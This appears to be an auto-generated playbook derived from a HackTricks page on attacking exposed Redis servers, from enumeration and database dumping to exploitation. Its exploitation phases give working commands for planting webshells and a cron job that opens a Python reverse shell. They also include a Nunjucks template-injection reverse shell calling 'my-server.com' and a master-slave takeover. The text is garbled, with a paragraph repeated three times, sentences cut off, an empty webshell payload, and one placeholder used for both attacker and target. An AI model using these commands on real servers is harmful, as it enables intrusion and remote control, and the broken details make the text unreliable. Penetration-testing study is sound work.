# 6379 - Pentesting Redis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-234CE8313D930A4A`
> Repository: shishirsub10/hacktricks
> Original path: network-services-pentesting/6379-pentesting-redis.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/6379-pentesting-redis.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** Unknown
**Difficulty:** 

## Description

From the docs: Redis is an open source (BSD licensed), in-memory data structure store, used as a database, cache and message broker). By default Redis uses a plain-text based protocol, but you have to keep in mind that it can also implement ssl/tls. Learn how to run Redis with ssl/tls here. Default port: 6379

## Concept

From the docs: Redis is an open source (BSD licensed), in-memory data structure store, used as a database, cache and message broker). By default Redis uses a plain-text based protocol, but you have to keep in mind that it can also implement ssl/tls. Learn how to run Redis with ssl/tls here. Default port: 6379

## Objective

Reproduce the documented solution for 6379 - Pentesting Redis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Basic Information
- Automatic Enumeration
- Banner
- Redis Authentication

## Tools

nmap, netcat, python, file, git

## Phases

### analysis: Basic Information

From the docs: Redis is an open source (BSD licensed), in-memory data structure store, used as a database, cache and message broker). By default Redis uses a plain-text based protocol, but you have to keep in mind that it can also implement ssl/tls. Learn how to run Redis with ssl/tls here. Default port: 6379

**Expected:** PORT     STATE SERVICE  VERSION
6379/tcp open  redis   Redis key-value store 4.0.9

### enumeration: Automatic Enumeration

Some automated tools that can help to obtain info from a redis instance:

```bash
nmap --script redis-info -sV -p 6379 
msf> use auxiliary/scanner/redis/redis_server
```

### analysis: Banner

Redis is a text based protocol, you can just send the command in a socket and the returned values will be readable. Also remember that Redis can run using ssl/tls (but this is very weird). In a regular Redis instance you can just connect using nc or you could also use redis-cli: The first command you could try is info. It may return output with information of the Redis instance or something like the following is returned: In this last case, this means that you need valid credentials to access th

```bash
nc -vn {target_ip} 6379
redis-cli -h {target_ip} # sudo apt-get install redis-tools
```

**Expected:** -NOAUTH Authentication required.

### analysis: Redis Authentication

By default Redis can be accessed without credentials. However, it can be configured to support only password, or username + password.\ It is possible to set a password in _redis.conf_ file with the parameter requirepass or temporary until the service restarts connecting to it and running: config set requirepass p@ss$12E45.\ Also, a username can be configured in the parameter masteruser inside the _redis.conf_ file. {% hint style="info" %} If only password is configured the username used is "defa

```bash
AUTH
```

### enumeration: **Authenticated enumeration**

If the Redis server permits anonymous connections or if you have obtained valid credentials, you can initiate the enumeration process for the service using the following commands: Other Redis commands can be found here and here. Note that the Redis commands of an instance can be renamed or removed in the _redis.conf_ file. For example this line will remove the command FLUSHDB: More about configuring securely a Redis service here: https://www.digitalocean.com/community/tutorials/how-to-install-an

**Expected:** INFO
[ ... Redis response with info ... ]
client list
[ ... Redis response with connected clients ... ]
CONFIG GET *
[ ... Get config ... ]
...
rename-command FLUSHDB ""

### exfiltration: **Dumping Database**

Inside Redis the databases are numbers starting from 0. You can find if anyone is used in the output of the command info inside the "Keyspace" chunk: Or you can just get all the keyspaces (databases) with: In that example the database 0 and 1 are being used. Database 0 contains 4 keys and database 1 contains 1. By default Redis will use database 0. In order to dump for example database 1 you need to do: In case you get the following error -WRONGTYPE Operation against a key holding the wrong kind

**Expected:** INFO keyspace
...
SELECT 1
[ ... Indicate the database ... ]
KEYS * 
[ ... Get Keys ... ]
GET 
[ ... Get Key ... ]
...
TYPE 
[ ... Type of the Key ... ]
LRANGE  0 -1
[ ... Get list items ... ]
HGET  
[ ... Get hash item ... ]

# If the type used is weird you can always do:
DUMP

### exploitation: Interactive Shell

redis-rogue-server can automatically get an interactive shell or a reverse shell in Redis(<=5.0.5).

```bash
./redis-rogue-server.py --rhost  --lhost
```

### exploitation: PHP Webshell

Info from here. You must know the path of the Web site folder: ​If the webshell access exception, you can empty the database after backup and try again, remember to restore the database.

Documented artifact:
root@Urahara:~# redis-cli -h {target_ip}
{target_ip}:6379> config set dir /usr/share/nginx/html
OK
{target_ip}:6379> config set dbfilename redis.php
OK
{target_ip}:6379> set test ""
OK
{target_ip}:6379> save
OK

### exploitation: Template Webshell

Like in the previous section you could also overwrite some html template file that is going to be interpreted by a template engine and obtain a shell. For example, following this writeup, you can see that the attacker injected a rev shell in an html interpreted by the nunjucks template engine: {% hint style="warning" %} Note that several template engines cache the templates in memory, so even if you overwrite them, the new one won't be executed. In this cases, either the developer left the autom

**Expected:** {{ ({}).constructor.constructor(
  "var net = global.process.mainModule.require('net'),
       cp = global.process.mainModule.require('child_process'),
       sh = cp.spawn('sh', []);
   var client = new net.Socket();
   client.connect(1234, 'my-server.com', function(){
      client.pipe(sh.stdin);
      sh.stdout.pipe(client);
      sh.stderr.pipe(client);
   });"
)()}}

### analysis: Crontab

The last example is for Ubuntu, for Centos, the above command should be: redis-cli -h {target_ip} config set dir /var/spool/cron/ This method can also be used to earn bitcoin ：yam

Documented artifact:
root@Urahara:~# echo -e "\n\n*/1 * * * * /usr/bin/python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"{target_ip}\",8888));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call([\"/bin/sh\",\"-i\"]);'\n\n"|redis-cli -h {target_ip} -x set 1
OK
root@Urahara:~# redis-cli -h {target_ip} config set dir /var/spool/cron/crontabs/
OK
root@Urahara:~# redis-cli -h {target_ip} config set dbfilename root
OK
root@Urahara:~# redis-cli -h {target_ip} save
OK

### analysis: Master-Slave Module

​The master redis all operations are automatically synchronized to the slave redis, which means that we can regard the vulnerability redis as a slave redis, connected to the master redis which our own controlled, then we can enter the command to our own redis.

Documented artifact:
master redis : {target_ip} (Hacker's Server)
slave  redis : {target_ip} (Target Vulnerability Server)
A master-slave connection will be established from the slave redis and the master redis:
redis-cli -h {target_ip} -p 6379
slaveof {target_ip} 6379
Then you can login to the master redis to control the slave redis:
redis-cli -h {target_ip} -p 6379
set mykey hello
set mykey2 helloworld

### analysis: SSRF talking to Redis

If you can send clear text request to Redis, you can communicate with it as Redis will read line by line the request and just respond with errors to the lines it doesn't understand: Therefore, if you find a SSRF vuln in a website and you can control some headers (maybe with a CRLF vuln) or POST parameters, you will be able to send arbitrary commands to Redis.

Documented artifact:
-ERR wrong number of arguments for 'get' command
-ERR unknown command 'Host:'
-ERR unknown command 'Accept:'
-ERR unknown command 'Accept-Encoding:'
-ERR unknown command 'Via:'
-ERR unknown command 'Cache-Control:'
-ERR unknown command 'Connection:'

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `network-services-pentesting/6379-pentesting-redis.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/network-services-pentesting/6379-pentesting-redis.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
